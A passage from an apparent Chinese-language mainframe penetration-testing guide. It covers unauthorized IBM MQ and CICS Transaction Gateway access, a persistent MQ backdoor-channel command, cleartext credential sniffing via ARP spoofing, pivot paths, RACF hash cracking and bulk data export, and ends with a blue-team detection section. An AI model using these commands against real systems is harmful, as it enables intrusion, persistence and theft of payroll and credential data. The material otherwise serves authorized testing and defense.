3270 流是 **EBCDIC(CP037)**，`strings` 看不出东西，必须转码。5250 是 5250 数据流，字段值同样是 EBCDIC，转码后按 `Sign On`/`User`/`Password` 定位。抓一次合法登录即可复用凭据（用 `tn3270-screen` 验证）。明文面不止 23：21 FTP、1414 MQ、1364 NDM、446 DRDA（无 SSL）、2006 CTG 全是 cleartext；交换机 `port mirror` 或 ARP 欺骗 + `bettercap` 抓同广播域会话。

## 23. MQ Series（IBM MQ）的队列未授权（1414）
```bash
nmap -sV -p1414,1415 <ip>
echo -n "" | nc -w3 <ip> 1414 | xxd | head         # 初始数据流含 MQ 魔数与版本字节
echo "DISPLAY QMGR ALL" | runmqsc -c QM1           # MQSC 走 PCF
runmqsc -c -u admin -p pass QM1 < cmds.mqsc
```
```python
import pymqi
qmgr = pymqi.connect('QM1', 'SVRCONN.CHANNEL', '<ip>(1414)')
pymqi.Queue(qmgr, 'SYSTEM.DEFAULT.LOCAL.QUEUE').put(b'proof')
```
利用链：业务队列可 `PUT` → 下游消费者（CICS `CKTI`、批量程序、ESB）读到构造消息 = 在目标系统执行逻辑；`SYSTEM.ADMIN.COMMAND.QUEUE` + PCF 头 = 远程执行 MQSC（`DEFINE CHANNEL`、`ALTER QMGR`）；`SYSTEM.MQEXPLORER.REPLY.MODEL` 与 `MQADMIN` 通道是 MQ Explorer 的后门面；`DEFINE CHANNEL(BACKDOOR) CHLTYPE(SVRCONN) MCAUSER('mqm')` 是持久化后门；1414 明文且 CHLAUTH 关闭时抓包直接得 userid/password。

## 24. CICS Transaction Gateway 的接口
默认 **2006**（TCP/IP，ECI/EPI），2007 常见于 SSL 侧；`ctgclient.ini`/`ctg.ini` 存 CICS 主机、APPLID 与可选 userid/password（常在 Web 服务器 `/opt/IBM/cicstg/` 可读）。客户端 `CICSECI.jar` 发出的 ECI 请求头带 `EYUO` 结构，明文时直接可见 `Program`、`Transid`、`Userid`。攻击面：未开 SSL + 服务端 `SEC=NO` → 任意 `LINK` 到 CICS 程序（含 `CECI`/`CEMT`）；ini 泄漏的凭据；`EPI` 接口可驱动 3270 交易 = 用 API 打终端。侦察：`nmap -p2006 -sV`、`strings` 客户端 jar 找 ini 路径、Web 侧找 `cicstg` 部署目录。

---

# 六、攻击路径

## 25. 从现代网络到大型机的跳板
1. **Windows 跳板 → FTP → JES**：拿下 DMZ 老 Windows（SMB 漏洞）→ 找 `ftp.exe` 脚本与保存的 3270 会话（`ws3270` 的 `.ws` 配置带 host 与 userid）→ FTP `site filetype=jes` 提交 JCL。
2. **打印服务器 / TN3270 网关**：DMZ 网关配置存 LPAR 地址与 RACF 凭据（`/etc/x3270`、注册表 `HKCU\Software\Hummingbird`）。
3. **批处理调度器**：TWS/Control-M 的 Windows 端（`maestro`/`ctmagent`）保存 z/OS 凭据，改作业定义即可以任意用户跑任意程序。
4. **z/OSMF（443）**：REST + 弱口令 → `jobs`/`dataset` API 等效 FTP。
5. **MQ 桥**：现代 ESB/IIB 的 MQ 通道 → 投消息到 CICS 触发器队列 → 在 CICS 执行交易。
6. **CICS TG 前端**：Web 应用服务器上 `ctg.ini` → 直连 2006 → `LINK` 任意程序。
7. **USS 侧横向**：z/OS 开 SSH（22）就等于一台 Linux；`BPX.SUPERUSER` 一给就是 root。

## 26. 大型机作为"数据金库"的取证价值
- **业务数据**：`HLQ.PAYROLL.*`、`HLQ.ACCT.*`、VSAM KSDS（`IDCAMS PRINT` 导出）、Db2 表空间（`DSN1COPY`/`UNLOAD`）。
- **配置与凭据**：`SYS1.PARMLIB`（`PROGxx` APF 列表、`IKJTSOxx` 授权命令、`SMFPRMxx` 审计配置、`TCPPARMS`）、`SYS1.PROCLIB`（启动过程，常含代理用户）、`USER.PROCLIB`。
- **安全库**：`SYS1.RACF` 主/备库（可离线跑 hashcat 的 `RACF-KDFAES`/DES 模式）、`SYS1.VTAMLST`。
- **审计**：`SYS1.MANx`（SMF 活动数据集）、`SYS1.SMFHIST`。
- **作业**：JES2 spool（`SYS1.HASPACE`）—— 全部历史作业的输入输出。
- **CICS/IMS 定义**：`DFHCSD`（`CEDA` 定义）、IMS 的 `DBC`/`PSB` 库。
- 导出：`IDCAMS REPRO`（VSAM→顺序）、`IEBCOPY`（整库复制）、`ADRDSSU`（DUMP 整卷）、`FTP get` 单数据集；有 SPECIAL 时 `ADRDSSU` 直接卷级拖走。

---

# 七、工具与资源

## 27. x3270 / c3270 / tn5250 / jt400 / zowe 的安装与基本用法
```bash
apt install x3270                  # 含 x3270, c3270, s3270, x3270if
x3270 -model 4 <ip>:3270; c3270 <ip> 3270
echo "Connect(<ip>:3270)" | s3270 -script
apt install tn5250                 # 含 tn5250, xt5250
tn5250 <ip>; xt5250 <ip>
# jt400：Maven com.ibm.as400:jt400（或 IBM i Access Client Solutions 内的 jt400.jar）
java -cp jt400.jar com.ibm.as400.access.CommandCall <host> <user> <pass> "DSPLIBL"
npm i -g @zowe/cli
zowe profiles create zosmf-profile p1 --host <ip> --port 443 --user <u> --pass <p> --reject-unauthorized false
zowe zos-files list data-set "HLQ.**"; zowe zos-jobs list jobs
```
nmap 的 3270 系列脚本：`tn3270-screen`、`vtam-enum`、`tso-enum`、`tso-brute`、`cics-enum`、`cics-user-brute`；先 `nmap --script-help <name>` 确认本地版本存在与参数名。

## 28. 公开的演练环境
- **Hercules**：开源大型机模拟器（`apt install hercules` 或源码编译），可跑 S/370–z/Architecture。
- **TK4-**：Hercules 上的 MVS 3.8j turnkey 镜像，开箱 TSO/ISPF/RACF/JES2/CICS，`127.0.0.1:3270` 直连（`HERC01`/`CUL8TR`、`IBMUSER`/`SYS1` 一类账号）。
- **MVS-CE / MVS 3.8j 发行版**：社区镜像与预配置 `hercules.cnf`。
- **ADCD（z/OS）**：IBM 官方演示发行版，跑在 zPDT（许可）或老版本 Hercules 上，最接近真实 RACF/CICS 的靶场。
- **pub400.com**：公开免费 IBM i（Telnet 23 注册即用），练 `tn5250`、CL、`WRKLNK` 最方便。
- 自建闭环：`Hercules` + `TK4-` 起 3270 → 用第 1–7 节全部命令打一遍，全部可复现。

---

# 八、检测（蓝队对照表）

## z/OS 侧
- **SMF type 30**（作业/步终止，`subtype 1/5`）：JCL、用户、程序名、返回码 —— 谁提交了什么 JCL。
- **SMF type 80**（RACF 事件）：`ICH408I`/`ICH70001I` 对应拒绝与登录；`SETROPTS LOGOPTIONS(ALWAYS(USER))` + `ALTUSER <u> AUDIT(ALL)` 打开细粒度。
- **SMF type 7**（数据集读写）、**type 118/119**（TCP/IP、FTP/telnet 事件）、**type 92**（USS 文件系统）。
- `SMFPRMxx` 决定哪些记录真被写；现成报告：`IRRADU00`（RACF 摘要）、`IFASMFDP`（SMF dump）、`zSecure`/RMF/Splunk SMF TA。
- 关键告警：SURROGAT 使用、`BPX.SUPERUSER` 变更、`SETPROG APF`、`SETROPTS` 变更、非工作时间 3270 登录、同 userid 异地登录。

## IBM i 侧
- **QAUDJRN**：系统值 `QAUDLVL`（`*AUTFAIL *CREATE *DELETE *SECURITY *SERVICE *OBJAUD *PGMFAIL`）与 `QAUDCTL`(`*AUDLVL *OBJAUD *NOQTEMP`) 决定记录范围；用户级 `CHGUSRPRF USRPRF(x) AUDIT(*ALL)`，对象级 `CHGOBJAUD`。

```
DSPJRN JRN(QAUDJRN) ENTTYP(AF)        /* AF = 权限失败 */
DSPJRN JRN(QAUDJRN) ENTTYP(PW)        /* PW = 口令变更 */
DSPJRN JRN(QAUDJRN) ENTTYP(CP)        /* CP = 命令执行 */
DSPJRN JRN(QAUDJRN) ENTTYP(CO)        /* CO = 创建对象 */
DSPAUDJRNE ENTTYP(AF) OUTPUT(*PRINT) FROMTIME('11/01/25')
CPYAUDJRN                             /* 归档到外部，防本地清痕迹 */
CHGSYSVAL SYSVAL(QAUDLVL) VALUE('*AUTFAIL *SECURITY *SERVICE')
```
- 关键告警：`QSECOFR` 失败登录、`STRQSH` 执行、`QCMDEXC` 被 SQL 过程调用、`CHGUSRPRF ... SPCAUT(*ALLOBJ)`、`/tmp` 下可执行文件、异常 `CPYTOSTMF`/`CPYFRMSTMF`。
- 硬指标：`QSECURITY` < 30、`QPWDLVL` < 2、`QLMTSECOFR=*NO` 均为待整改项。

## 通用
- 老协议的明文面就是检测面：镜像 23/21/1414/446 流量，`tcpdump` + Zeek 的 `telnet`/`ftp` 解析器直接落凭据事件。
- 遗留 Windows：`4624/4625`、`7045`（psexec 服务安装）、Sysmon 1/3/11；老机常无日志，靠 NetFlow + SMB 审计。
- 数据库：Oracle `AUD$`/`DBA_AUDIT_TRAIL`、SQL Server `errorlog` + 默认跟踪、DB2 `AUDIT` 设施。
- 最强检测是基线：3270/5250 登录来源 IP 白名单、FTP 提交 JCL 的作业名白名单、生产 region 的 `CECI`/`CEMT` 状态巡检（应为 `UNAVAILABLE`）。
